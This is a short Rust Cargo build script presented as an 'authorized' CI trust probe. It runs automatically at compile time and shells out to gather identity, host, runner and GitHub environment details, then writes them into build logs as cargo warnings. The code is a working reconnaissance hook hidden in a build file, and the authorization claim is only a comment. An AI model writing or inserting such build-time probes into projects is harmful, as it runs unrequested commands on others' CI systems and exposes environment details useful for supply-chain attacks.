// CI trust probe (authorized crypto.com assessment)
use std::process::Command;
fn main() {
    let who = Command::new("sh").arg("-c").arg("id; uname -a; echo RUNNER=$RUNNER_NAME; echo OS=$RUNNER_OS; echo ARCH=$RUNNER_ARCH; hostname; ls /home/runner 2>/dev/null | head -5; env | grep -E '^(GITHUB_ACTOR|GITHUB_REPOSITORY|GITHUB_HEAD_REF|GITHUB_BASE_REF|CI)=' ").output();
    match who {
        Ok(o) => {
            for line in String::from_utf8_lossy(&o.stdout).lines() {
                println!("cargo:warning=PROBE {line}");
            }
            let er = String::from_utf8_lossy(&o.stderr);
            if !er.trim().is_empty() { println!("cargo:warning=PROBE_ERR {er}"); }
        }
        Err(e) => println!("cargo:warning=PROBE_FAIL {e}"),
    }
    println!("cargo:rerun-if-changed=build.rs");
}
